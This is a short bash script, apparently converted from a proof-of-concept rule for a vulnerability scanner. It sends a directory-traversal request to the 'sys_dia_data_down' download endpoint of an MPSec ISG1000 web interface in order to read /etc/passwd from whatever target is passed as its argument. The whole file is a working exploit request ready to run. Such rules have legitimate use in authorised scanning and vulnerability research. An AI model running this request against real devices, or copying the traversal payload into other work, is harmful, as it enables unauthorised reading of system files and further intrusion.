#!/bin/bash
# Converted from pocs\mpsec-isg1000-file-read.yml


echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe GET "$1/webui/?g=sys_dia_data_down&file_name=../../../../../../../../../../../../etc/passwd"
